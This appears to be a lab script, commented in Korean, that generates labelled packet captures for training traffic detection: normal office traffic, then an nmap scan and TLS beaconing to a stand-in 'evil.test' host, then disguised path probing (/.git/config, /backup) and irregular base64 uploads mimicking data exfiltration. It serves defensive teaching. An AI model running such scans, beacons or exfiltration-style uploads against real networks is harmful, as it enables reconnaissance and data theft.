#!/usr/bin/env bash
# 실습 10: 학습용 플로우 데이터 만들기 (약 2분)
#   구간 A(정상만) -> 구간 B(정상 + 노골적 공격) -> 구간 C(정상 + 정상처럼 꾸민 공격)
# 결과: captures/ch10/{A,B,C}.pcap
cd "$(dirname "$0")/../.."
x() { docker compose exec -T "$@"; }
mkdir -p captures/ch10

normal() {   # 내부 PC의 평범한 업무 트래픽: 웹, DNS, 메일, 파일 서버
  local end=$((SECONDS+$1))
  while [ $SECONDS -lt $end ]; do
    x pc sh -c '
      curl -s --noproxy "*" -o /dev/null http://www.hanbit.test/ ;
      dig +short www.hanbit.test >/dev/null ;
      curl -s --noproxy "*" -o /dev/null http://10.20.30.20:8080/budget-2027.txt ;
      [ $(( $(od -An -N1 -tu1 /dev/urandom) % 3 )) -eq 0 ] && printf "EHLO pc\r\nQUIT\r\n" | nc -w 2 198.51.100.12 25 >/dev/null ;
      sleep 0.$(( $(od -An -N1 -tu1 /dev/urandom) % 9 + 1 ))'
  done
}
cap() { x router sh -c "timeout $2 tcpdump -U -ni mon0 -w /captures/ch10/$1.pcap" >/dev/null 2>&1 & }

echo "구간 A: 정상 트래픽 40초"
cap A 42; sleep 1; normal 40; wait

echo "구간 B: 정상 + 포트 스캔 + 비콘"
cap B 42; sleep 1
( x attacker nmap -sS -Pn -T4 -p 1-300 198.51.100.10 >/dev/null 2>&1 ) &
( for i in $(seq 1 10); do x pc sh -c 'echo | openssl s_client -connect 203.0.113.20:443 -servername update-check.evil.test >/dev/null 2>&1'; sleep 3; done ) &
normal 40; wait

echo "구간 C: 정상 + 정상처럼 꾸민 공격 (웹 요청으로 위장한 정찰, 업무 시간처럼 불규칙한 반출)"
cap C 42; sleep 1
( for p in /admin /backup /.git/config /login /api /old /test /config.php; do x attacker curl -s --noproxy '*' -o /dev/null "http://198.51.100.10$p"; sleep 2; done ) &
( for i in $(seq 1 6); do x pc curl -s --noproxy '*' -o /dev/null -d "q=$(head -c 300 /dev/urandom | base64 -w0)" http://203.0.113.20/search; sleep $((RANDOM % 5 + 2)); done ) &
normal 40; wait
echo "완료: captures/ch10/A.pcap B.pcap C.pcap"
